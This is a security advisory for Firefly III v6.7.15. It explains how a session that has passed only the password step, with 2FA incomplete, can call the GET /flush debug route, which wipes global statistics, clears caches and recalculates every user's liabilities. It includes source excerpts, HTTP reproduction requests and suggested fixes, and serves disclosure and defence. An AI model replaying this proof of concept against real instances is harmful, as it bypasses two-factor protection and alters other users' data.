# Firefly III: a password-only (pre-2FA) session can invoke the global `/flush` route and wipe statistics for every user

## Summary

Firefly III routes `GET /flush` through the `user-simple-auth` middleware group. That group only runs `Authenticate`; it deliberately does **not** run `MFAMiddleware` (the source comment says the group exists so users "can always log out"). `DebugController::flush()` is nevertheless a destructive, application-wide operation: it deletes every row of the global `period_statistics` table, clears the cache and the config/route/view caches, recalculates liabilities for **all** users' liability accounts, and optionally recalculates balances for every account.

As a result, an attacker who knows a password of a 2FA-protected account but does not have the second factor can still complete the login form, land in the pre-2FA state where every other page shows the one-time-password form, and then call `/flush` to perform those global writes. Because the route is a GET, Laravel's CSRF middleware does not apply, so a top-level cross-site navigation (SameSite=Lax allows GET) is enough to trigger it from a victim browser as well.

This was verified end-to-end on a stock `fireflyiii/core:version-6.7.15` container: after a password-only login the session was gated by the OTP form on `/home` and `/profile`, yet `GET /flush` returned 200 and executed, deleting the sentinel `period_statistics` row and clearing a cache probe.

## Affected versions

- Firefly III v6.7.15 (commit `18542db456d7324d2572e9e8d6f5974f463d1960`, image `fireflyiii/core:version-6.7.15`, PHP 8.6.0 / Laravel 13.45.0).
- The route has been in the non-2FA group since it was introduced in 6.4.3 (`routes/web.php` at tag `6.4.3` line 122), and the group composition has not changed since; all releases from 6.4.3 through 6.7.15 are affected.

## Root cause

`routes/web.php:143-149` (v6.7.15):

```php
Route::group(
    ['middleware' => 'user-simple-auth', 'namespace' => 'FireflyIII\Http\Controllers'],
    static function (): void {
        Route::get('error', ['uses' => 'DebugController@displayError', 'as' => 'error']);
        Route::post('logout', ['uses' => 'Auth\LoginController@logout', 'as' => 'logout']);
        Route::get('flush', ['uses' => 'DebugController@flush', 'as' => 'flush']);
        Route::get('routes', ['uses' => 'DebugController@routes', 'as' => 'routes']);
    }
);
```

`bootstrap/app.php:120-129` defines the group with authentication only:

```php
// "simple auth" means the user must be logged in and present,
// but does not have to be 2FA authenticated. This is so all users
// can always log out, for example.
$middleware->appendToGroup('user-simple-auth', [
    Authenticate::class,
]);
```

`app/Http/Controllers/DebugController.php:110-136` performs cross-user writes with no ownership or role check:

```php
public function flush(Request $request): View
{
    if ($this->hasNoTables() || $this->isOldVersionInstalled()) {
        throw new FireflyException('This is not the moment.');
    }
    Preferences::mark();
    $request->session()->forget(['start', 'end', '_previous', 'viewRange', 'range', 'is_custom_range', 'temp-mfa-secret', 'temp-mfa-codes']);

    Cache::clear();
    Artisan::call('config:clear');
    Artisan::call('route:clear');
    Artisan::call('view:clear');

    PeriodStatistic::query()->where('id', '>', 0)->delete();

    // also do some recalculations.
    Artisan::call('correction:recalculates-liabilities');
    if (true === AppConfiguration::get('use_running_balance', config('firefly.feature_flags.running_balance_column'))->data) {
        AccountBalanceCalculator::recalculateAll(false);
    }
    ...
}
```

`correction:recalculates-liabilities` (`app/Console/Commands/Correction/TriggersCreditCalculation.php:53-64`) selects liability accounts with no user filter and recalculates each of them, so one request touches every user's data:

```php
$accounts = Account::leftJoin('account_types', 'accounts.account_type_id', 'account_types.id')->whereIn(
    'account_types.type',
    config('firefly.valid_liabilities')
)->get(['accounts.*']);
foreach ($accounts as $account) {
    $this->processAccount($account);
}
```

## Preconditions

- The instance has at least one account with 2FA enabled (the normal MFA deployment).
- The attacker knows that account's password but not the current TOTP code (stolen password / password-spray success), or is trying to make a logged-in victim's browser fire the GET.
- For the cross-user effects, the instance has multiple users or liability accounts; the wipe of `period_statistics` and the cache clear are global even on a single-user instance.

## Reproduction

Test fixture: a stock v6.7.15 container, one owner account (`admin@example.com`) with MFA enabled by storing a valid base32 TOTP secret in `users.mfa_secret` (the middleware only checks that the column is non-null), one sentinel row in `period_statistics`, and a cache probe `ff_probe=yes`.

Step 1 — unauthenticated `GET /flush` is rejected, so the route does require a session:

```http
GET /flush HTTP/1.1
Host: 127.0.0.1:21860
```

```http
HTTP/1.1 302 Found
Location: http://127.0.0.1:21860/login
Content-Length: 358
```

Step 2 — log in with the password only; MFA is enabled but not yet satisfied (the response is a normal redirect, no OTP form yet):

```http
POST /login HTTP/1.1
Host: 127.0.0.1:21860
Content-Type: application/x-www-form-urlencoded
Cookie: firefly_iii_session=<session>; XSRF-TOKEN=<token>
Content-Length: 118

_token=Dkc0fuXWNMU9oTHxUqAZi3pzv0AwkSJuyH6uSI3P&email=admin%40example.com&password=Str0ng%21Passw0rd%232026&remember=1
```

```http
HTTP/1.1 302 Found
Location: http://127.0.0.1:21860
Content-Length: 334
```

Step 3 — the same session is in the pre-2FA state: `/home` renders the one-time-password form (5096 bytes of body) instead of the dashboard:

```http
GET /home HTTP/1.1
Host: 127.0.0.1:21860
Cookie: firefly_iii_session=<session>
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<p class="login-box-msg">To continue, please enter your two factor authentication code. Your application can generate it for you.</p>
<form action="http://127.0.0.1:21860/two-factor/submit" method="post">
```

`GET /profile` returns the same OTP gate (5096 bytes), confirming that the account is 2FA-protected and the session has not completed the second factor.

Step 4 — the same pre-2FA session calls `/flush`; no CSRF token is sent, and the route executes:

```http
GET /flush HTTP/1.1
Host: 127.0.0.1:21860
Cookie: firefly_iii_session=<session>
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<!--
(FLUSH)
If the base href URL begins with "http://" but you are sure it should start with "https://",
-->
<title> - Firefly III</title>
...
<link rel="modulepreload" as="script" href="http://127.0.0.1:21860/build/assets/flush-Yv23znqz.js" ...>
```

The response body is the `flush` view (4217 bytes), served instead of a redirect or an OTP challenge.

Step 5 — the global state changed as a direct result of step 4:

```text
ps_count=0
cache=NULL
```

`period_statistics` had a sentinel row before the request and now has zero rows; the `ff_probe` cache entry that was `yes` is now `NULL`. The liability recalculation and optional all-account balance recalculation ran as part of the same request.

## Impact

- A 2FA-protected account is reduced to password-only for this operation: the second factor does not gate a global destructive action.
- Any authenticated user (including a low-privilege user on a multi-user instance) deletes the global `period_statistics` table and triggers liability recalculation for every user's liability accounts; with `use_running_balance` enabled, every account balance is recalculated as well.
- `Cache::clear()` plus config/route/view cache clears degrade the whole instance; the recalculation work is proportional to the number of accounts and can be repeated to consume CPU.
- Because the route is a GET with no CSRF token, a cross-site `<img>`/top-level navigation from any page on the instance is enough to trigger it in a logged-in victim's browser (SameSite=Lax cookies are sent on top-level GET).

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:L — 5.4 (Medium). The authentication-bypass aspect (pre-2FA access) is the primary defect; impact is scored conservatively because the deleted rows are derived statistics that can be rebuilt.

## Suggested fix

- Move `flush` (and any other state-changing debug route) to the `user-full-auth` group, or restrict it to an administrator/CLI-only path.
- Make the operation a POST protected by CSRF, not a GET.
- At minimum, do not perform application-wide writes from a route reachable before the second factor is verified.

## References

- Firefly III v6.7.15 source: `routes/web.php:143-149`, `bootstrap/app.php:120-135`, `app/Http/Controllers/DebugController.php:110-136`, `app/Console/Commands/Correction/TriggersCreditCalculation.php:53-64` (commit `18542db456d7324d2572e9e8d6f5974f463d1960`).
- Firefly III v6.7.15 release image `fireflyiii/core:version-6.7.15`.
